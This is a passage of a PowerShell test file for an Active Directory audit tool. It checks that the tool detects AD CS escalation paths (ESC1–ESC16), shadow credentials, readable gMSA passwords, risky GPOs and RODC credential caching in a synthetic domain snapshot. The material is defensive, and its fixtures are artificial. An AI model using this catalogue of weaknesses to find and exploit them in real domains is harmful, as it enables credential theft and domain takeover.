$rOldTrust = Invoke-Analysis $snapOldTrust
Assert-True (-not (Has $rOldTrust 'trust_inactive' 'partner.example')) 'trust_inactive silent when the snapshot has no whenChanged'
Assert-True (@($rOldTrust.NotEvaluated | Where-Object { $_.Type -eq 'trust_inactive' }).Count -eq 1) 'trust_inactive listed as not evaluated on an older snapshot'

# ------------------------------------------------------------------ AD CS
Write-Host "[adcs]"
Assert-True (Has $r 'adcs_esc1' 'Moose ESC1 Vulnerable' 'Critical') 'ESC1 detected (supplies subject + client auth + no approval)'
Assert-True (Has $r 'adcs_esc2' 'Moose ESC2 AnyPurpose' 'Critical') 'ESC2 detected (Any Purpose)'
Assert-True (Has $r 'adcs_esc3' 'Moose ESC3 EnrollAgent' 'High') 'ESC3 detected (enrollment agent)'
Assert-True (Has $r 'adcs_esc4' 'Moose ESC4 WeakACL' 'High') 'ESC4 detected (writable template)'
Assert-True (Has $r 'adcs_low_priv_enroll' 'Moose Web Server') 'client-auth enrollable template flagged'
Assert-True (-not (Has $r 'adcs_esc1' 'Moose User')) 'admins-only template not flagged'
Assert-True (-not (Has $r 'adcs_esc1' 'Moose Web Server')) 'approval-gated template not ESC1'
Assert-True (Has $r 'adcs_ca_cert_expiring' 'MOOSEBANK-CA') 'CA cert expiry flagged'
Assert-True (-not (Has $r 'adcs_manual_checks' 'MOOSEBANK-CA')) 'no manual AD CS note when the CA settings were read'
Assert-True (Has $r 'adcs_esc6' 'MOOSEBANK-CA' 'High') 'on-CA: ESC6 (EDITF_ATTRIBUTESUBJECTALTNAME2)'
Assert-True ((Has $r 'adcs_esc7' 'MOOSEBANK-CA' 'High') -and @($r.Findings | Where-Object { $_.Type -eq 'adcs_esc7' })[0].Detail -match 'MOOSEBANK\\Helpdesk \(Issue and Manage Certificates\)' -and @($r.Findings | Where-Object { $_.Type -eq 'adcs_esc7' })[0].Detail -notmatch 'Domain Admins|Authenticated') 'on-CA: ESC7 names only the non-Tier 0 officer'
Assert-True (Has $r 'adcs_esc8' 'MOOSEBANK-CA' 'High') 'on-CA: ESC8 (web enrollment installed)'
Assert-True (Has $r 'adcs_esc11' 'MOOSEBANK-CA' 'High') 'on-CA: ESC11 (InterfaceFlags without IF_ENFORCEENCRYPTICERTREQUEST)'
Assert-True (-not (Has $r 'adcs_esc16' 'MOOSEBANK-CA')) 'on-CA: no ESC16 while the SID extension is kept'
Assert-True (@($r.NotEvaluated | Where-Object { $_.Type -like 'adcs_esc*' }).Count -eq 0) 'on-CA: all ESC checks evaluated when the CA was read'
$snapCa = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$caReg = @($snapCa.adcs.enrollmentServices)[0].caRegistry
$caReg.disableExtensionList = @('1.3.6.1.4.1.311.25.2'); $caReg.interfaceFlags = 0x241; $caReg.webEnrollment = $null
$caReg.securityAces = @($caReg.securityAces) + @([PSCustomObject]@{ sid = 'S-1-5-11'; name = 'NT AUTHORITY\Authenticated Users'; mask = 1 })
$rCa = Invoke-Analysis $snapCa
Assert-True ((Has $rCa 'adcs_esc16' 'MOOSEBANK-CA') -and -not (Has $rCa 'adcs_esc11' 'MOOSEBANK-CA') -and (Has $rCa 'adcs_esc7' 'MOOSEBANK-CA' 'Critical')) 'on-CA: ESC16 flagged, ESC11 clean with 0x200, ESC7 Critical for Authenticated Users'
Assert-True (-not (Has $rCa 'adcs_esc8' 'MOOSEBANK-CA') -and @($rCa.NotEvaluated | Where-Object { $_.Type -eq 'adcs_esc8' -and $_.Reason -match 'could not be identified on MOOSEBANK-CA' }).Count -eq 1) 'on-CA: unknown roles make ESC8 not evaluated, not clean'
$snapCaOld = Import-ADSnapshot (Join-Path $tmp 'demo.json')
@($snapCaOld.adcs.enrollmentServices)[0].PSObject.Properties.Remove('caRegistry')
$rCaOld = Invoke-Analysis $snapCaOld
Assert-True ((Has $rCaOld 'adcs_manual_checks' 'MOOSEBANK-CA') -and -not (Has $rCaOld 'adcs_esc6' 'MOOSEBANK-CA') -and @($rCaOld.NotEvaluated | Where-Object { $_.Type -in 'adcs_esc6', 'adcs_esc7', 'adcs_esc8', 'adcs_esc11', 'adcs_esc16' }).Count -eq 5 -and @($rCaOld.NotEvaluated | Where-Object { $_.Type -eq 'adcs_esc1' }).Count -eq 0) 'on-CA: an unread CA keeps the manual note, the 5 on-CA checks are not evaluated, LDAP checks still run'
Assert-True (Has $r 'adcs_esc9' 'Moose ESC9 NoSecExt' 'High') 'ESC9 detected (no security extension)'
Assert-True (Has $r 'adcs_esc15' 'Moose ESC15 SchemaV1' 'High') 'ESC15 detected (schema v1 + supplies subject)'
Assert-True (Has $r 'adcs_esc13' 'Moose ESC13 PolicyLink' 'Critical') 'ESC13 detected (issuance policy linked to a privileged group)'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'adcs_esc13' })[0].Detail -match 'Domain Admins') 'ESC13 finding names the linked group'
Assert-True (-not (Has $r 'adcs_low_priv_enroll' 'Moose ESC9 NoSecExt')) 'ESC9 template not double-flagged as low-priv-enroll'
Assert-True (Has $r 'pre_win2000_anonymous' 'Pre-Windows 2000 Compatible Access') 'pre-Win2000 anonymous membership'

# ------------------------------------------- new detections
Write-Host "[new detections]"
Assert-True (Has $r 'gmsa_password_readable' 'gmsa_sql$' 'High') 'gMSA password readable by non-Tier 0 (Helpdesk)'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'gmsa_password_readable' })[0].Detail -match 'Helpdesk') 'gMSA finding names the non-Tier 0 reader'
Assert-True (Has $r 'shadow_credentials_present' 'svc_sql_admin' 'High') 'key credential on a privileged account flagged'
Assert-True (-not (Has $r 'shadow_credentials_present' 'user001')) 'no shadow-cred finding on non-privileged accounts'
Assert-True (Has $r 'precreated_computer_account' 'PRESTAGE01$' 'Medium') 'pre-created computer (PASSWD_NOTREQD) flagged'
Assert-True (Has $r 'gpo_dangerous_acl' 'MooseBank DC Extra' 'Critical') 'editable GPO linked to DC OU = Critical'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'gpo_dangerous_acl' })[0].Detail -match 'Helpdesk') 'GPO ACL finding names the non-Tier 0 principal'
Assert-True (-not (Has $r 'gpo_dangerous_acl' 'Default Domain Controllers Policy')) 'GPO with no dangerous ACE not flagged'
# From Adalanche: code GPOs run from shares, broad groups made local admin, more takeover attributes.
Assert-True ((Has $r 'gpo_runs_code_from_share' 'MooseBank DC Extra: \\fs01.moosebank.local\it$\dc-tools.cmd' 'Critical') -and (Has $r 'gpo_runs_code_from_share' 'Workstation Baseline: \\fs01\inventory\agent.exe' 'Medium')) 'GPO code from a share: DC GPO Critical, unlinked GPO Medium'
Assert-True (-not @($r.Findings | Where-Object { $_.Type -eq 'gpo_runs_code_from_share' -and $_.Object -match 'NETLOGON' }).Count -and @($r.Findings | Where-Object { $_.Type -eq 'gpo_runs_code_from_share' -and $_.Detail -match 'cleanmgr' }).Count -eq 0) 'GPO code from NETLOGON or a local path not flagged'
Assert-True ((Has $r 'gpo_broad_local_group' 'Workstation Baseline: local Administrators' 'High') -and (Has $r 'gpo_broad_local_group' 'Workstation Baseline: local Remote Desktop Users' 'Medium') -and -not @($r.Findings | Where-Object { $_.Type -eq 'gpo_broad_local_group' -and $_.Object -match 'DC Extra' }).Count) 'Domain Users as local admin High, Authenticated Users as RDP Medium, a named admin group not flagged'
foreach ($attr in @{ '00fbf30c-91fe-11d1-aebc-0000f80367c1' = 'altSecurityIdentities'; 'bf9679a8-0de6-11d0-a285-00aa003049e2' = 'scriptPath'; 'bf967a05-0de6-11d0-a285-00aa003049e2' = 'profilePath'; 'bf967a68-0de6-11d0-a285-00aa003049e2' = 'userAccountControl'; '4c164200-20c0-11d0-a768-00aa003049e2' = 'User-Account-Restrictions' }.GetEnumerator()) {
    Assert-True ((Get-AceDanger ([PSCustomObject]@{ accessType = 'Allow'; rights = 'WriteProperty'; objectType = $attr.Key })) -match $attr.Value) "write to $($attr.Value) counts as a dangerous ACE"
}
Assert-True ($null -eq (Get-AceDanger ([PSCustomObject]@{ accessType = 'Allow'; rights = 'WriteProperty'; objectType = 'bf967950-0de6-11d0-a285-00aa003049e2' }))) 'write to description is not a dangerous ACE'
# Older snapshots without GPO scripts/groups: not evaluated, and silent.
$oldGpo = Import-ADSnapshot (Join-Path $tmp 'demo.json')
foreach ($p in 'execution', 'localGroups') { $oldGpo.gpo.PSObject.Properties.Remove($p) }
$rOld = Invoke-Analysis $oldGpo
Assert-True (-not @($rOld.Findings | Where-Object { $_.Type -in 'gpo_runs_code_from_share', 'gpo_broad_local_group' }).Count -and @($rOld.NotEvaluated | Where-Object { $_.Type -eq 'gpo_broad_local_group' }).Count -eq 1) 'old snapshot: GPO scripts/groups checks not evaluated and silent'
Assert-True (-not (Has $r 'password_policy_min_age_zero' 'Default Domain Policy')) 'min password age 1 day -> no finding'
Assert-True (-not (Has $r 'password_policy_history_weak' 'Default Domain Policy')) 'password history 24 -> no finding'
Assert-True (Has $r 'adcs_esc10' 'Domain Controllers' 'High') 'ESC10 detected (StrongCertificateBindingEnforcement weakened via GPO)'
Assert-True (Has $r 'auth_policy_silo_unused' 'moosebank.local' 'Low') 'authentication policy silo non-adoption flagged'

# --- AD-adjacent services: DNS, logging, CA key
Write-Host "[ad-adjacent]"
Assert-True (Has $r 'dns_insecure_updates' 'moosebank.local' 'High') 'DNS non-secure dynamic updates flagged'
Assert-True (Has $r 'dns_zone_transfer_allowed' 'moosebank.local' 'Medium') 'DNS zone transfer to any server flagged'
Assert-True (Has $r 'dns_scavenging_disabled' 'moosebank.local' 'Low') 'DNS aging/scavenging disabled flagged'
Assert-True (Has $r 'dns_dangerous_record' 'wpad (moosebank.local)' 'High') 'WPAD DNS record flagged'
Assert-True (Has $r 'cmdline_audit_not_enabled' 'Domain Controllers') 'command-line auditing gap flagged'
Assert-True (Has $r 'powershell_logging_not_enabled' 'Domain Controllers') 'PowerShell logging gap flagged'
Assert-True (Has $r 'kerberos_armoring_not_enforced' 'Domain Controllers' 'Low') 'Kerberos armoring not enforced flagged'
Assert-True (Has $r 'adcs_weak_ca_key' 'MOOSEBANK-CA' 'High') 'weak CA key (1024-bit) flagged'

# --- PingCastle gap closures
Write-Host "[pingcastle gaps]"
Assert-True (Has $r 'dc_password_old' 'DC02$' 'Medium') 'DC machine password not rotated flagged'
Assert-True (-not (Has $r 'dc_password_old' 'DC01$')) 'healthy DC machine password not flagged'
Assert-True (Has $r 'dc_subnet_missing' 'moosebank.local' 'Low') 'no subnets declared flagged'
Assert-True (Has $r 'sysvol_frs' 'moosebank.local' 'Medium') 'SYSVOL on FRS flagged'
Assert-True (Has $r 'unix_password_present' 'svc_app' 'High') 'UNIX password attribute flagged'
Assert-True (Has $r 'rodc_tier0_unprotected' 'Denied RODC Password Replication Group' 'Medium') 'Tier 0 not protected from RODC caching flagged'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'rodc_tier0_unprotected' })[0].Detail -match 'krbtgt') 'RODC finding names the unprotected principals'
Assert-True (Has $r 'smb1_server_enabled' 'Domain Controllers' 'High') 'SMBv1 enabled via GPO flagged'
Assert-True (Has $r 'unc_hardening_disabled' 'Domain Controllers' 'Medium') 'UNC hardened paths not configured flagged'

# --- HardenAD gap closures
Write-Host "[hardenad gaps]"
Assert-True (Has $r 'netlogon_vulnerable_channel' 'Domain Controllers' 'Critical') 'ZeroLogon enforcement disabled flagged'
Assert-True (Has $r 'llmnr_enabled' 'Domain Controllers' 'Medium') 'LLMNR not disabled flagged'
Assert-True (Has $r 'spooler_on_dc' 'Domain Controllers' 'Medium') 'Print Spooler on DC flagged'
# With the real service state of each DC, the GPO gap alone is not enough to flag it.
function Set-SpoolerState { param($Snap, [hashtable]$Modes)
    foreach ($s in @($Snap.health.dcState)) {
        $m = $Modes["$($s.dc)"]; if (-not $m) { continue }
        $s | Add-Member -NotePropertyName spoolerStartMode -NotePropertyValue $m -Force
        $s | Add-Member -NotePropertyName spoolerState -NotePropertyValue $(if ($m -eq 'Disabled') { 'Stopped' } else { 'Running' }) -Force
    }
}
$snapSp = Import-ADSnapshot (Join-Path $tmp 'demo.json')
Set-SpoolerState $snapSp @{ 'dc01.moosebank.local' = 'Disabled'; 'dc02.moosebank.local' = 'Disabled' }
$rSp = Invoke-Analysis $snapSp
Assert-True (Has $rSp 'spooler_on_dc' 'Domain Controllers') 'spooler: a DC that could not be read keeps the finding (with a note)'
Assert-True (@($rSp.Findings | Where-Object { $_.Type -eq 'spooler_on_dc' })[0].Detail -match 'could not be checked') 'spooler: unreadable DC is mentioned in the detail'
$snapSp.health.dcState = @($snapSp.health.dcState | Where-Object { -not $_.error })
$rSp = Invoke-Analysis $snapSp
Assert-True (-not (Has $rSp 'spooler_on_dc' 'Domain Controllers')) 'spooler: Disabled on every DC read is not flagged even without a GPO'
Set-SpoolerState $snapSp @{ 'dc02.moosebank.local' = 'Auto' }
$rSp = Invoke-Analysis $snapSp
Assert-True ((Has $rSp 'spooler_on_dc' 'Domain Controllers') -and (@($rSp.Findings | Where-Object { $_.Type -eq 'spooler_on_dc' })[0].Detail -match 'dc02\.moosebank\.local \(Auto, Running\)')) 'spooler: a DC with the Spooler not disabled is named in the detail'
Assert-True (Has $r 'cached_credentials' 'Domain Controllers' 'Medium') 'cached credentials high/unset flagged'

# --- AD-audit tool gap closures
Write-Host "[ad-audit gaps]"
Assert-True (Has $r 'sysvol_script_secrets' 'mapdrives.bat' 'High') 'SYSVOL logon script with password flagged'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'circular_group_nesting' }).Count -eq 1) 'circular group nesting detected once'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'circular_group_nesting' })[0].Detail -match 'G-Loop-A' -and @($r.Findings | Where-Object { $_.Type -eq 'circular_group_nesting' })[0].Detail -match 'G-Loop-B') 'circular nesting names both groups'
Assert-True (-not (Has $r 'password_policy_max_age' 'Default Domain Policy')) 'max password age 90 -> no finding'
$mMax = Import-ADSnapshot (Join-Path $tmp 'demo.json'); $mMax.domain.passwordPolicy.maxPasswordAgeDays = 0
Assert-True (Has (Invoke-Analysis $mMax) 'password_policy_max_age' 'Default Domain Policy' 'Medium') 'max password age 0 (never expires) flagged'

# --- ADScan gap closures
Write-Host "[adscan gaps]"
# SyncLAPSPassword: Get-Changes + In-Filtered-Set without Get-Changes-All. DCSync holders are not reported twice.
Assert-True (Has $r 'sync_laps_rights' 'MOOSEBANK\svc.dirsync' 'High') 'DirSync rights (Get-Changes + In-Filtered-Set) flagged'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'sync_laps_rights' }).Count -eq 1) 'DCSync holders and the default ERODC Get-Changes ACE are not sync_laps_rights'
# SPN-jacking: only an orphan target of this domain counts.
Assert-True (Has $r 'delegation_orphan_spn' 'SRV-SQL01$' 'Medium') 'constrained delegation to an SPN nobody holds flagged'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'delegation_orphan_spn' })[0].Detail -match 'srv-files-old' -and @($r.Findings | Where-Object { $_.Type -eq 'delegation_orphan_spn' })[0].Detail -notmatch 'sql02') 'orphan SPN finding names only the orphan target'
Assert-True (-not (Has $r 'delegation_orphan_spn' 'svc_iis_deleg')) 'delegation to a DC host (cifs/ via HOST/) is not orphan'
$snapSj = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$sjWeb = @($snapSj.computers | Where-Object { $_.samAccountName -eq 'SRV-WEB01$' })[0]
$sjWeb.allowedToDelegateTo = @('cifs/files.child.moosebank.local', 'http/portal.partner.example', 'cifs/SRV-APP01')
$sjSql = @($snapSj.computers | Where-Object { $_.samAccountName -eq 'SRV-SQL01$' })[0]
$sjSql.userAccountControl = [int64]$sjSql.userAccountControl -bor 0x1000000
$rSj = Invoke-Analysis $snapSj
Assert-True (-not (Has $rSj 'delegation_orphan_spn' 'SRV-WEB01$')) 'targets in a child or foreign domain, or on a known short host name, are not orphan'
Assert-True (Has $rSj 'delegation_orphan_spn' 'SRV-SQL01$' 'High') 'orphan SPN with protocol transition = High'
# Point and Print: an explicit 0 is High, silent install Critical, not configured is the safe default.
Assert-True (Has $r 'point_and_print_unsafe' 'Domain Controllers' 'Critical') 'Point and Print to non-admins with no prompt = Critical'
$snapPp = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$ppGpo = @($snapPp.gpo.gpos | Where-Object { $_.displayName -eq 'Default Domain Policy' })[0]
$ppGpo.registryValues.PSObject.Properties.Remove('MACHINE\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint\NoWarningNoElevationOnInstall')
Assert-True (Has (Invoke-Analysis $snapPp) 'point_and_print_unsafe' 'Domain Controllers' 'High') 'Point and Print to non-admins with the prompt kept = High'
$ppGpo.registryValues.PSObject.Properties.Remove('MACHINE\Software\Policies\Microsoft\Windows NT\Printers\PointAndPrint\RestrictDriverInstallationToAdministrators')
Assert-True (-not (Has (Invoke-Analysis $snapPp) 'point_and_print_unsafe' 'Domain Controllers')) 'Point and Print not configured -> no finding'
# ESC5: control of PKI objects; Cert Publishers and Tier 0 are expected there.
Assert-True (Has $r 'adcs_esc5' 'MOOSEBANK\IT-Ops' 'High') 'ESC5: non-Tier 0 WriteDacl on the CA object flagged'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'adcs_esc5' }).Count -eq 1) 'ESC5: Cert Publishers and Tier 0 rights on PKI objects not flagged'
Assert-True ((Has $rCaOld 'adcs_manual_checks' 'MOOSEBANK-CA') -and @($rCaOld.Findings | Where-Object { $_.Type -eq 'adcs_manual_checks' })[0].Detail -match 'ESC11/ESC16') 'manual AD CS note lists ESC11 and ESC16'
$snapE5 = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$e5Acl = @($snapE5.adcs.pkiAcls | Where-Object { $_.target -eq 'NTAuthCertificates' })[0]
$e5Acl.ownerSid = "$rootSidX-513"; $e5Acl.ownerName = 'MOOSEBANK\Domain Users'
Assert-True (Has (Invoke-Analysis $snapE5) 'adcs_esc5' 'MOOSEBANK\Domain Users' 'Critical') 'ESC5: domain-wide group owning NTAuthCertificates = Critical'
$snapE5.adcs.PSObject.Properties.Remove('pkiAcls')
$rE5 = Invoke-Analysis $snapE5
Assert-True (-not @($rE5.Findings | Where-Object { $_.Type -eq 'adcs_esc5' }).Count -and (@($rE5.NotEvaluated | ForEach-Object { $_.Type }) -contains 'adcs_esc5') -and -not (@($rE5.NotEvaluated | ForEach-Object { $_.Type }) -contains 'adcs_esc1')) 'old snapshot without PKI ACLs: ESC5 not evaluated and silent, other ESCs still evaluated'
# RODC password replication policy and cached Tier 0 credentials.
Assert-True (Has $r 'rodc_prp_too_broad' 'RODC01' 'High') 'RODC allowed list with Domain Users flagged'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'rodc_prp_too_broad' })[0].Detail -match 'Domain Users' -and @($r.Findings | Where-Object { $_.Type -eq 'rodc_prp_too_broad' })[0].Detail -notmatch 'denied list') 'RODC policy finding names the broad group; denied list intact'
Assert-True (Has $r 'rodc_tier0_revealed' 'RODC01' 'Critical') 'Tier 0 password cached on an RODC managed by non-Tier 0 = Critical'
$rvDet = @($r.Findings | Where-Object { $_.Type -eq 'rodc_tier0_revealed' })[0].Detail
Assert-True ($rvDet -match 'adm\.neri' -and $rvDet -notmatch 'user005' -and $rvDet -notmatch 'RODC01\$' -and $rvDet -match 'Helpdesk') 'revealed list: only Tier 0 accounts named, managedBy mentioned'
$snapRo = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$roDc = @($snapRo.domainControllers | Where-Object { $_.isReadOnly })[0]
$roDc.rodcPolicy.managedBy = @($snapRo.groups | Where-Object { $_.sid -eq "$rootSidX-512" })[0].distinguishedName
$roDc.rodcPolicy.allowed = @(@($snapRo.groups | Where-Object { $_.sid -eq "$rootSidX-571" })[0].distinguishedName)
$roDc.rodcPolicy.denied = @()
$rRo = Invoke-Analysis $snapRo
Assert-True (Has $rRo 'rodc_tier0_revealed' 'RODC01' 'High') 'Tier 0 password cached on an RODC managed by Tier 0 = High'
Assert-True ((Has $rRo 'rodc_prp_too_broad' 'RODC01') -and @($rRo.Findings | Where-Object { $_.Type -eq 'rodc_prp_too_broad' })[0].Detail -match 'denied list' -and @($rRo.Findings | Where-Object { $_.Type -eq 'rodc_prp_too_broad' })[0].Detail -notmatch 'Domain Users') 'RODC denied list without the Denied RODC group flagged'
$roDc.PSObject.Properties.Remove('rodcPolicy')
$rRo = Invoke-Analysis $snapRo
$neRo = @($rRo.NotEvaluated | ForEach-Object { $_.Type })
Assert-True (($neRo -contains 'rodc_prp_too_broad') -and ($neRo -contains 'rodc_tier0_revealed') -and -not @($rRo.Findings | Where-Object { $_.Type -like 'rodc_prp*' -or $_.Type -eq 'rodc_tier0_revealed' }).Count -and -not ($neRo -contains 'rodc_tier0_unprotected')) 'old snapshot without the RODC policy: both checks not evaluated and silent'
$snapRe = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$snapRe.meta.collectionErrors = @([PSCustomObject]@{ section = 'rodcPolicy'; message = 'RODC01: Access is denied (synthetic)' })
Assert-True (@(Get-NotEvaluatedChecks -Index (New-SnapshotIndex -Snapshot $snapRe) -Snapshot $snapRe | Where-Object { $_.Type -eq 'rodc_tier0_revealed' }).Count -eq 1) 'RODC policy read failure: checks not evaluated'


# --- "Detecting and mitigating Active Directory compromises" (ASD/CISA/NSA/CCCS/NCSC, Sept 2026),
#     plus the PingCastle and Purple Knight indicators that went with it.
Write-Host "[asd 2026 gaps]"
# Shadow Credentials: a Tier 0 user and a domain controller object. The DC is Critical and is
# reported even though a DC is not a member of any Tier 0 group.
Assert-True (Has $r 'shadow_credentials_present' 'svc_sql_admin' 'High') 'key credential on a Tier 0 user flagged'
Assert-True (Has $r 'shadow_credentials_present' 'DC02$' 'Critical') 'key credential on a domain controller object = Critical'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'shadow_credentials_present' }).Count -eq 2) 'key credentials on ordinary accounts are not reported'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'shadow_credentials_present' -and $_.Object -eq 'DC02$' })[0].Detail -match 'active compromise') 'the DC key credential finding says it is never legitimate'
# Key Admins / Enterprise Key Admins: empty by default, and able to write msDS-KeyCredentialLink.
Assert-True (Has $r 'key_admins_populated' 'adm.gialli' 'Medium') 'member of Key Admins flagged'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'key_admins_populated' }).Count -eq 1) 'Enterprise Key Admins is empty: no finding'
$snapKa = Import-ADSnapshot (Join-Path $tmp 'demo.json')
@($snapKa.groups | Where-Object { $_.sid -eq "$rootSidX-526" })[0].members = @()
Assert-True (@((Invoke-Analysis $snapKa).Findings | Where-Object { $_.Type -eq 'key_admins_populated' }).Count -eq 0) 'empty Key Admins: no finding'
# Orphan RODC krbtgt: krbtgt_12345 is linked by RODC01, krbtgt_55555 by nothing.
Assert-True (Has $r 'rodc_krbtgt_orphan' 'krbtgt_55555' 'Medium') 'krbtgt account no RODC links flagged'
Assert-True (-not (Has $r 'rodc_krbtgt_orphan' 'krbtgt_12345')) 'krbtgt linked by an RODC is not orphan'
Assert-True (-not (Has $r 'rodc_krbtgt_orphan' 'krbtgt_AzureAD')) 'the Entra Kerberos server object is not taken for an RODC krbtgt'
$snapKl = Import-ADSnapshot (Join-Path $tmp 'demo.json')
@($snapKl.domainControllers | Where-Object { $_.isReadOnly })[0].rodcPolicy.PSObject.Properties.Remove('krbtgtLink')
$rKl = Invoke-Analysis $snapKl
Assert-True (@($rKl.Findings | Where-Object { $_.Type -eq 'rodc_krbtgt_orphan' }).Count -eq 0 -and (@($rKl.NotEvaluated | ForEach-Object { $_.Type }) -contains 'rodc_krbtgt_orphan')) 'older snapshot without msDS-KrbTgtLink: not evaluated and silent, not clean'
# Lockout: the demo has none at all, so the "too permissive" variant is tested on its own.
Assert-True (-not (Has $r 'password_policy_lockout_weak' 'Default Domain Policy')) 'lockout threshold 0 is password_policy_no_lockout, not the weak-lockout finding'
$snapLo = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$snapLo.domain.passwordPolicy.lockoutThreshold = 50; $snapLo.domain.passwordPolicy.lockoutDurationMinutes = 5
$rLo = Invoke-Analysis $snapLo
Assert-True ((Has $rLo 'password_policy_lockout_weak' 'Default Domain Policy' 'Low') -and -not (Has $rLo 'password_policy_no_lockout' 'Default Domain Policy')) '50 attempts and a 5-minute lockout flagged'
Assert-True (@($rLo.Findings | Where-Object { $_.Type -eq 'password_policy_lockout_weak' })[0].Detail -match 'threshold 50' -and @($rLo.Findings | Where-Object { $_.Type -eq 'password_policy_lockout_weak' })[0].Detail -match 'duration 5 minutes') 'the weak-lockout finding names both the threshold and the duration'
$snapLo.domain.passwordPolicy.lockoutThreshold = 5; $snapLo.domain.passwordPolicy.lockoutDurationMinutes = 30
Assert-True (-not (Has (Invoke-Analysis $snapLo) 'password_policy_lockout_weak' 'Default Domain Policy')) '5 attempts and 30 minutes: no finding'
# Machine password rotation on an active member, and the DC side of it.
Assert-True (Has $r 'computer_password_old' 'SRV-OLD2008$' 'Medium') 'active computer whose machine password froze flagged'
Assert-True (-not (Has $r 'computer_password_old' 'DC02$')) 'a DC goes to dc_password_old, not to computer_password_old'
Assert-True (-not (Has $r 'computer_password_old' 'KIOSK-PRE01$')) 'a never-joined computer is timeroast_computer_password, not computer_password_old'
Assert-True (-not (Has $r 'computer_password_old' 'WKS-W7-01$')) 'a stale computer is stale_computer, not computer_password_old'
Assert-True (Has $r 'dc_refuse_password_change' 'Domain Controllers' 'Medium') 'RefusePasswordChange on the DCs flagged'
# Cert Publishers: the CA host belongs there, nothing else does.
Assert-True (Has $r 'cert_publishers_unexpected' 'user001' 'Medium') 'user in Cert Publishers flagged'
Assert-True (Has $r 'cert_publishers_unexpected' 'SRV-WEB01$' 'Medium') 'non-CA server in Cert Publishers flagged'
Assert-True (-not (Has $r 'cert_publishers_unexpected' 'CA01$')) 'the CA computer account in Cert Publishers is expected'
$snapCp = Import-ADSnapshot (Join-Path $tmp 'demo.json')
$snapCp.adcs.collected = $false
$rCp = Invoke-Analysis $snapCp
Assert-True ((Has $rCp 'cert_publishers_unexpected' 'user001') -and -not (Has $rCp 'cert_publishers_unexpected' 'SRV-WEB01$') -and @($rCp.Findings | Where-Object { $_.Type -eq 'cert_publishers_unexpected' })[0].Detail -match 'AD CS was not collected') 'without AD CS only members that cannot be a CA are reported, and the detail says so'
# Duplicate SPN.
Assert-True (Has $r 'duplicate_spn' 'http/app01.moosebank.local' 'Medium') 'SPN held by two accounts flagged'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'duplicate_spn' }).Count -eq 1) 'SPNs held once, and a host SPN in two forms, are not duplicates'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'duplicate_spn' })[0].Detail -match 'svc_app' -and @($r.Findings | Where-Object { $_.Type -eq 'duplicate_spn' })[0].Detail -match 'SRV-WEB01\$') 'the duplicate-SPN finding names both holders'
# gMSA in use: the demo has one, so the finding is tested on a domain without.
Assert-True (-not (Has $r 'gmsa_not_used' 'moosebank.local')) 'a domain with a gMSA is clean'
$snapGm = Import-ADSnapshot (Join-Path $tmp 'demo.json')
@($snapGm.serviceAccounts | Where-Object { $_.samAccountName -eq 'gmsa_sql$' })[0].isGroupManaged = $false
Assert-True (Has (Invoke-Analysis $snapGm) 'gmsa_not_used' 'moosebank.local' 'Low') 'only standalone MSAs and SPN users: gmsa_not_used'
$snapGm2 = Import-ADSnapshot (Join-Path $tmp 'demo.json')
foreach ($m in @($snapGm2.serviceAccounts)) { $m.PSObject.Properties.Remove('isGroupManaged') }
$rGm2 = Invoke-Analysis $snapGm2
Assert-True (@($rGm2.Findings | Where-Object { $_.Type -eq 'gmsa_not_used' }).Count -eq 0 -and (@($rGm2.NotEvaluated | ForEach-Object { $_.Type }) -contains 'gmsa_not_used')) 'older snapshot that does not split gMSA from sMSA: not evaluated and silent'
# dSHeuristics, character by character.
Assert-True (Has $r 'anonymous_ldap_enabled' 'moosebank.local' 'High') 'dSHeuristics character 7 = 2 still flagged'
Assert-True (Has $r 'dsheuristics_list_object' 'moosebank.local' 'Low') 'fDoListObject flagged'
Assert-True (Has $r 'dsheuristics_anonymous_nspi' 'moosebank.local' 'High') 'fAllowAnonNSPI flagged'
Assert-True (Has $r 'dsheuristics_adminsdholder_exempt' 'moosebank.local' 'High') 'dwAdminSDExMask flagged'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'dsheuristics_adminsdholder_exempt' })[0].Detail -match 'Account Operators, Server Operators, Print Operators, Backup Operators') 'the dwAdminSDExMask finding names every excluded operator group'
Assert-True (Has $r 'dsheuristics_spn_uniqueness_off' 'moosebank.local' 'High') 'DoNotVerifyUPNAndOrSPNUniqueness flagged'
Assert-True (@($r.Findings | Where-Object { $_.Type -eq 'dsheuristics_spn_uniqueness_off' })[0].Detail -match 'userPrincipalName uniqueness, servicePrincipalName uniqueness') 'the UPN/SPN uniqueness finding decodes the bits'
Assert-True (Has $r 'dsheuristics_ldap_add_unprotected' 'moosebank.local' 'Medium') 'CVE-2021-42291 hardening left at 0 flagged'
Assert-True (Has $r 'dsheuristics_confidential_cleartext' 'moosebank.local' 'High') 'DisableConfidentialAttributeEncryptionRequirements flagged'
$snapDs = Import-ADSnapshot (Join-Path $tmp 'demo.json')
# Hardened: anonymous operations blocked, every switch back to 0, CVE-2021-42291 enforced.
$dsOk = @('0') * 31
$dsOk[9] = '1'; $dsOk[19] = '2'; $dsOk[27] = '2'; $dsOk[28] = '2'; $dsOk[29] = '3'
$snapDs.domain.dsHeuristics = -join $dsOk
$rDs = Invoke-Analysis $snapDs
